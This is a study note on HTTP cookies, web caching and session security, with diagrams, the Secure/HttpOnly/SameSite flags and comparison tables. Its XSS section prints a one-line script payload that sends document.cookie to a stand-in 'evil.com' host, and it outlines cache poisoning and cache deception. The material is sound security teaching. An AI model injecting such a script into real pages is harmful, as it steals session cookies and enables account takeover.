# Topic 3: HTTP Cookies, Web Cache, and Session Security

**Module**: Module 5  
**Subject**: Information and Cyber Security (IT-801)  

---

## 1. Simple Definitions

### A. What is an HTTP Cookie?
> An **HTTP Cookie** (also called a **Web Cookie** or **Browser Cookie**) is a small piece of text data (maximum **4 KB**) sent by a web server to a user's web browser via the `Set-Cookie` HTTP response header. The browser stores it locally and automatically sends it back to the same server with every subsequent HTTP request via the `Cookie` request header.

### B. Why Were Cookies Invented?
Because the **HTTP protocol is completely stateless** (the server forgets who you are the instant a page finishes loading), websites need a way to remember a user across multiple page clicks. Cookies give HTTP a **"memory" (state)**!

### Easy Real-Life Analogy to Remember
Think of a **Hospital OPD Token Slip** or a **Cloakroom Dry-Cleaning Ticket**:
1. The first time you visit the counter, the clerk checks your ID and hands you a **stamped paper token `#9482`** (`Set-Cookie`).
2. Every time you come back to the counter, you simply show token `#9482` (`Cookie`) so the clerk immediately knows who you are without asking you to fill out the registration form again!
3. **The Security Risk**: If a thief steals token `#9482` from your pocket (**Cookie Theft / Session Hijacking**), the thief can walk up to the counter and claim your belongings!

---

## 2. Diagram: How HTTP Cookies Work

```
+-------------------+                                            +-------------------+
|                   |  1. POST /login (user=rahul&pass=1234)     |                   |
|                   | -----------------------------------------> |                   |
|                   |                                            |                   |
|                   |  2. HTTP/1.1 200 OK                        |                   |
|    Web Browser    |     Set-Cookie: session_id=xyz987; HttpOnly|    Web Server     |
|     (Client)      | <----------------------------------------- |  (Bank Website)   |
|                   |                                            |                   |
| [Stores Cookie in |  3. GET /my-account                        | [Looks up xyz987  |
|  Browser Jar]     |     Cookie: session_id=xyz987              |  in Session DB -> |
|                   | -----------------------------------------> |  "Welcome Rahul"] |
+-------------------+                                            +-------------------+
```

---

## 3. Types of HTTP Cookies

1. **Session Cookies (Transient / In-Memory Cookies)**:
   - Stored **only in temporary RAM** while the browser is open.
   - They do **not** have an `Expires` or `Max-Age` attribute.
   - The moment the user closes the browser window, the session cookie is **deleted permanently**.
   - *Used for*: Online banking login sessions and shopping carts.
2. **Persistent Cookies (Permanent / Disk Cookies)**:
   - Saved on the user's **hard disk / SSD** with an explicit expiration date (`Expires=Wed, 21 Oct 2026` or `Max-Age=31536000`).
   - Remain stored even after the browser or computer is restarted.
   - *Used for*: *"Remember Me"* login checkboxes, dark-mode theme preferences, and language settings.
3. **First-Party vs. Third-Party Cookies**:
   - **First-Party Cookie**: Set by the website domain the user is directly visiting (e.g., `amazon.in`).
   - **Third-Party Cookie**: Set by an external advertising or analytics domain embedded inside the page (e.g., `doubleclick.net`), used for **cross-site user tracking** (privacy risk!).

---

## 4. Security Problems with Cookies & How to Secure Them

### Three Major Cookie Attacks:
1. **Cross-Site Scripting (XSS) Cookie Theft**:
   - An attacker injects malicious JavaScript (`<script>fetch('http://evil.com?c='+document.cookie)</script>`) into a webpage to read the victim's session cookie and send it to the hacker.
2. **Network Sniffing (Sidejacking)**:
   - If a website sends cookies over unencrypted `http://`, an attacker on public Wi-Fi intercepts the cookie in transit.
3. **Cross-Site Request Forgery (CSRF)**:
   - A malicious website tricks the victim's browser into sending an unauthorized request (like transferring money) to a bank website where the user is already logged in, because the browser automatically attaches the bank's cookie!

### Three Mandatory Cookie Security Flags (Write This in Exam!):
```http
Set-Cookie: session_id=xyz987; Secure; HttpOnly; SameSite=Strict
```

| Cookie Security Flag | What It Does | Which Attack It Prevents |
| :--- | :--- | :--- |
| **`Secure`** | Instructs the browser to transmit the cookie **ONLY over encrypted HTTPS** connections (never over plain HTTP). | **Network Sniffing / MITM Eavesdropping** |
| **`HttpOnly`** | Forbids client-side JavaScript (`document.cookie`) from accessing or reading the cookie. | **Cross-Site Scripting (XSS) Cookie Theft** |
| **`SameSite=Strict` / `Lax`** | Prevents the browser from sending the cookie along with cross-site requests initiated by external websites. | **Cross-Site Request Forgery (CSRF)** |

---

## 5. Web Cache and Its Security Issues

### A. What is a Web Cache?
> A **Web Cache** (Browser Cache, Proxy Cache, or CDN Cache like Cloudflare) is a temporary storage layer that saves copies of frequently requested web responses (HTML pages, images, stylesheets, scripts) close to the user so future requests for the same URL can be served immediately without contacting the origin server again.

```
[ User Browser ] <---> [ Browser / CDN Proxy Cache ] <---> [ Origin Web Server ]
                       (Serves saved copy instantly!)
```

### B. Security Risks of Web Caching
1. **Caching of Sensitive Private Data on Shared Computers**:
   - If a user logs into their bank account or email on a public/college lab computer and the browser caches the account statement page on disk, the **next person** who sits at that computer can press the Back button or open the browser cache folder to read their private bank balance!
   - **Defense**: Servers must send the HTTP header:
     ```http
     Cache-Control: no-store, no-cache, must-revalidate, private
     ```
2. **Web Cache Poisoning Attack**:
   - An attacker tricks a shared Proxy/CDN Cache into storing a **malicious or defaced response** under a legitimate URL (e.g., `https://bank.com/login.js`) by manipulating unkeyed HTTP headers (like `X-Forwarded-Host`).
   - Once the shared cache is poisoned, **every legitimate user** who visits `bank.com` is served the hacker's malicious script directly from the cache!
3. **Web Cache Deception Attack**:
   - An attacker tricks a logged-in victim into visiting a URL like `https://bank.com/my-profile/nonexistent.css`. The origin server returns the victim's private profile HTML, and the naive CDN sees `.css` at the end and **publicly caches the victim's private profile** for the attacker to download!

---

## 6. Comparison Table: HTTP Cookies vs. Web Cache

| S.No. | Parameter | HTTP Cookies | Web Cache |
| :--- | :--- | :--- | :--- |
| **1.** | **Primary Purpose** | Maintains **user state, login sessions, and preferences**. | Improves **website loading speed** and reduces server bandwidth. |
| **2.** | **Typical Data Stored** | Small key-value strings (`session_id`, cart ID, theme). | Static files (images, CSS, JS, HTML documents). |
| **3.** | **Maximum Size** | Very small (**~4 KB** per cookie). | Large (**Megabytes to Gigabytes**). |
| **4.** | **Sent with Every Request?** | **Yes**, automatically sent to the server in every HTTP request header. | **No**, kept locally in browser/CDN to avoid sending requests. |
| **5.** | **Main Security Threat** | Session Hijacking, XSS Theft, CSRF. | Web Cache Poisoning, Sensitive Data Exposure on shared PCs. |

---

## 7. Advantages, Disadvantages & Applications

### Advantages
- **Cookies**: Enable seamless login sessions, personalized dashboards, and e-commerce shopping carts over stateless HTTP.
- **Web Cache**: Dramatically reduces page load latency, saves mobile data, and protects origin servers from traffic spikes.

### Disadvantages
- **Cookies**: Third-party cookies invade user privacy by tracking browsing habits across websites; stolen session cookies lead to account takeover.
- **Web Cache**: Can serve stale/outdated content or leak private pages if `Cache-Control` headers are misconfigured.

### Real-World Applications
1. **E-Commerce & Net-Banking**: Session cookies keep you logged into Amazon or SBI while browsing products.
2. **Content Delivery Networks (CDNs)**: Cloudflare and Akamai use global Web Caches to serve websites in milliseconds worldwide.